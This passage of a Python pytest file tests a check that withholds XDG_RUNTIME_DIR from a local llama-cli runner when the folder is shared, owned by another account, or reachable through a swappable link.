    assert text in (gpu_files.runtime_dir_problem(value) or "")


def test_a_file_is_not_a_runtime_folder(base: Path) -> None:
    file = base / "not-a-folder"
    file.write_text("x")
    assert gpu_files.runtime_dir_problem(str(file)) == f"{file} is not a folder"
    assert "XDG_RUNTIME_DIR" not in _runtime(str(file))[0]


def test_an_empty_runtime_setting_is_dropped_without_a_note() -> None:
    child, held = _runtime("")
    assert "XDG_RUNTIME_DIR" not in child and held == []
    assert "XDG_RUNTIME_DIR" not in _runtime("   ")[0]


def test_no_runtime_setting_changes_nothing() -> None:
    env = {"PATH": "/bin"}
    assert "XDG_RUNTIME_DIR" not in gpu_files.withheld(env)
    assert gpu_files.held_back(env) == []


@pytest.mark.skipif(not ROOT, reason="needs root to give the folder to another account")
def test_a_runtime_folder_of_another_account_is_held_back(base: Path) -> None:
    folder = _folder(base / "theirs", 0o700)
    os.chown(folder, 65534, 65534)
    problem = gpu_files.runtime_dir_problem(str(folder))
    assert problem == (f"{folder} belongs to another account (uid 65534); it must be a folder "
                       f"of your own")
    assert "XDG_RUNTIME_DIR" not in _runtime(str(folder))[0]


def test_a_runtime_folder_inside_a_folder_others_can_swap_is_held_back(base: Path) -> None:
    open_parent = _folder(base / "open", 0o777)
    folder = _folder(open_parent / "run", 0o700)
    problem = gpu_files.runtime_dir_problem(str(folder))
    assert problem is not None and "other users can add or swap files in" in problem
    assert "XDG_RUNTIME_DIR" not in _runtime(str(folder))[0]


def test_a_private_runtime_folder_in_sticky_tmp_is_fine(base: Path) -> None:
    """Like `/tmp/runtime-<you>`: others can't rename or replace a folder of yours there."""
    sticky = _folder(base / "tmp-like", 0o1777)
    folder = _folder(sticky / "runtime-me", 0o700)
    assert gpu_files.runtime_dir_problem(str(folder)) is None


def test_a_link_to_a_private_runtime_folder(base: Path) -> None:
    real = _folder(base / "real", 0o700)
    link = base / "link"
    link.symlink_to(real)
    assert gpu_files.runtime_dir_problem(str(link)) is None
    # A link to a shared folder is judged by where it leads.
    shared = _folder(base / "shared", 0o777)
    bad = base / "bad-link"
    bad.symlink_to(shared)
    assert "mode 777" in (gpu_files.runtime_dir_problem(str(bad)) or "")
    # A link others could swap (it sits in a folder they can write to) is refused too.
    swappable = _folder(base / "open", 0o777) / "link"
    swappable.symlink_to(real)
    assert "other users can add or swap" in (gpu_files.runtime_dir_problem(str(swappable)) or "")


def test_a_shared_runtime_folder_is_noted_at_start_and_ai_jobs_still_run(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    shared = _folder(rig["root"] / "shared-run", 0o777)
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(shared))
    note = (f"XDG_RUNTIME_DIR is set but is never passed to llama-cli (runtime-dir-v1: {shared} "
            f"is open to other accounts (mode 777); it must be mode 700).")
    assert demo_worker.run_file_notes() == [note]
    assert _executor().available()[0]
    assert _executor().execute(PAYLOAD) == "The Salty Hoe"


def test_a_private_runtime_folder_gives_no_note(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(_folder(rig["root"] / "run-me", 0o700)))
    assert demo_worker.run_file_notes() == []


def _echo_runtime_cli(rig: dict[str, Path]) -> str:
    """A stand-in llama-cli that prints the XDG_RUNTIME_DIR it was handed."""
    cli = rig["root"] / "bin" / "llama-cli"
    cli.write_text('#!/bin/sh\necho "runtime=${XDG_RUNTIME_DIR-unset}"\n')
    cli.chmod(0o755)
    return str(cli)


@pytest.mark.parametrize("mode, passed", [(0o700, True), (0o777, False), (0o755, False)])
def test_what_llama_cli_really_gets(rig: dict[str, Path], mode: int, passed: bool) -> None:
    folder = _folder(rig["root"] / f"run-{mode:o}", mode)
    env = {"PATH": "/usr/bin:/bin", "TMPDIR": str(rig["tmp"]), "XDG_RUNTIME_DIR": str(folder)}
    out = llm_runner.run(_echo_runtime_cli(rig), Path(rig["root"] / "models" / "tiny.gguf"),
                         "x", max_tokens=1, seed=1, timeout_s=30,
                         config=llm_runner.config_from_env({}), env=env)
    assert out.strip() == (f"runtime={folder}" if passed else "runtime=unset")


def test_the_command_line_check_names_the_runtime_rule(
        base: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK,
                 *gpu_files.WRITE_FLAGS):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("HOME", str(_home(base)))
    shared = _folder(base / "shared", 0o777)
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(shared))
    assert gpu_files.main([]) == 0  # a note, never a failure
    out = capsys.readouterr().out
    assert (f"note (runtime-dir-v1: {shared} is open to other accounts (mode 777); it must be "
            f"mode 700): XDG_RUNTIME_DIR is set but is never passed to llama-cli.") in out


def test_the_rule_is_named_in_the_help(capsys: pytest.CaptureFixture[str]) -> None:
    with pytest.raises(SystemExit):
        gpu_files.main(["--help"])
    assert "runtime-dir-v1" in " ".join(capsys.readouterr().out.split())
